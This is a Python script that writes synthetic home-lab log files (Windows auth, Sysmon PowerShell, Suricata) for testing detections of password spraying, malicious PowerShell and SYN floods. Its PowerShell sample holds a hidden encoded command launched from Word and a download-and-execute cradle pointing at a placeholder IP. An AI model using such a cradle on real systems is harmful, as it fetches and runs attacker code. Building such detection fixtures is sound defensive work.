#!/usr/bin/env python3
"""Generate clearly labelled SAMPLE log data for three home-lab SOC investigations.

All events are synthetic, created 2026-12-16 for detection testing.
No production, employer, or real user data is used.
Lab addressing reuses Zagham's documented soc-labs DoS lab networks
(192.168.56.0/24 server side, 192.168.96.0/24 client side) where relevant.
"""
import json, os, random
random.seed(42)
OUT = os.path.join(os.path.dirname(__file__), "..", "data")
os.makedirs(OUT, exist_ok=True)

# --- Investigation 1: Windows authentication failures (Security log shape) ---
auth = []
base = "2026-12-16T"
# Normal morning logons
for i, (user, ip) in enumerate([("z.arshad", "192.168.56.21"), ("lab.user1", "192.168.56.22"),
                                ("lab.user2", "192.168.56.23"), ("svc_backup", "192.168.56.30")]):
    auth.append({"time": f"{base}08:0{i}:11", "event_id": 4624, "user": user, "src_ip": ip,
                 "logon_type": 2, "workstation": "LAB-WS01", "sample": True})
# One fat-finger failure then success (benign pattern the detector must not escalate alone)
auth.append({"time": f"{base}08:14:02", "event_id": 4625, "user": "lab.user1", "src_ip": "192.168.56.22",
             "logon_type": 2, "failure_reason": "0xC000006A bad password", "sample": True})
auth.append({"time": f"{base}08:14:40", "event_id": 4624, "user": "lab.user1", "src_ip": "192.168.56.22",
             "logon_type": 2, "workstation": "LAB-WS02", "sample": True})
# Password spray / brute force from one lab source against three accounts, then one success
users = ["administrator", "z.arshad", "lab.user2"]
t = 0
for round_ in range(9):
    for u in users:
        auth.append({"time": f"{base}09:{10 + t // 60:02d}:{t % 60:02d}", "event_id": 4625, "user": u,
                     "src_ip": "192.168.96.50", "logon_type": 3,
                     "failure_reason": "0xC000006A bad password", "sample": True})
        t += 7
auth.append({"time": f"{base}09:14:05", "event_id": 4624, "user": "lab.user2", "src_ip": "192.168.96.50",
             "logon_type": 3, "workstation": "LAB-WS03", "sample": True})
auth.append({"time": f"{base}09:14:31", "event_id": 4672, "user": "lab.user2", "src_ip": "192.168.96.50",
             "note": "special privileges assigned (sample)", "sample": True})
auth.sort(key=lambda e: e["time"])
with open(os.path.join(OUT, "sample_windows_auth.jsonl"), "w") as f:
    for e in auth: f.write(json.dumps(e) + "\n")

# --- Investigation 2: Suspicious PowerShell (Sysmon Event 1 + ScriptBlock 4104 shape) ---
ps = [
 {"time": f"{base}08:30:00", "event_id": 1, "host": "LAB-WS01", "user": "z.arshad",
  "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
  "parent_image": "C:\\Windows\\explorer.exe",
  "command_line": "powershell.exe -NoProfile -Command Get-Service | Where-Object Status -eq Running", "sample": True},
 {"time": f"{base}08:41:00", "event_id": 1, "host": "LAB-WS02", "user": "lab.user1",
  "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
  "parent_image": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
  "command_line": "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
  "sample": True},
 {"time": f"{base}08:41:04", "event_id": 4104, "host": "LAB-WS02", "user": "lab.user1",
  "script_block": "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/a.ps1')", "sample": True},
 {"time": f"{base}08:41:09", "event_id": 3, "host": "LAB-WS02", "user": "lab.user1",
  "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
  "dest_ip": "198.51.100.23", "dest_port": 80, "sample": True},
 {"time": f"{base}09:02:00", "event_id": 1, "host": "LAB-WS01", "user": "svc_backup",
  "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
  "parent_image": "C:\\Windows\\System32\\svchost.exe",
  "command_line": "powershell.exe -ExecutionPolicy Bypass -File C:\\Scripts\\backup.ps1", "sample": True},
]
with open(os.path.join(OUT, "sample_sysmon_powershell.jsonl"), "w") as f:
    for e in ps: f.write(json.dumps(e) + "\n")

# --- Investigation 3: Suricata eve.json alerts (real lab rule shapes, sample events) ---
eve = []
for i in range(6):  # normal ICMP checks from lab client
    eve.append({"timestamp": f"{base}08:0{i}:00.000000-0500", "event_type": "alert",
                "src_ip": "192.168.96.198", "dest_ip": "192.168.56.10", "proto": "ICMP",
                "alert": {"signature": "ICMP Ping Detected", "signature_id": 1000002, "severity": 3}, "sample": True})
for i in range(140):  # SYN burst inside 60 seconds, crosses sid 1000003 threshold shape
    eve.append({"timestamp": f"{base}10:05:{i % 60:02d}.{(i * 37) % 1000:03d}000-0500", "event_type": "alert",
                "src_ip": "192.168.96.50", "dest_ip": "192.168.56.10", "dest_port": 80, "proto": "TCP",
                "alert": {"signature": "Possible SYN Flood", "signature_id": 1000003, "severity": 2}, "sample": True})
for i in range(24):  # port scan pattern: many dest ports, one source, short window
    eve.append({"timestamp": f"{base}10:07:{i:02d}.000000-0500", "event_type": "flow",
                "src_ip": "192.168.96.50", "dest_ip": "192.168.56.10", "dest_port": 20 + i * 37,
                "proto": "TCP", "flow": {"state": "new", "pkts_toserver": 1, "pkts_toclient": 0}, "sample": True})
eve.sort(key=lambda e: e["timestamp"])
with open(os.path.join(OUT, "sample_suricata_eve.jsonl"), "w") as f:
    for e in eve: f.write(json.dumps(e) + "\n")

print(f"auth={len(auth)} powershell={len(ps)} suricata={len(eve)} written to {os.path.normpath(OUT)}")
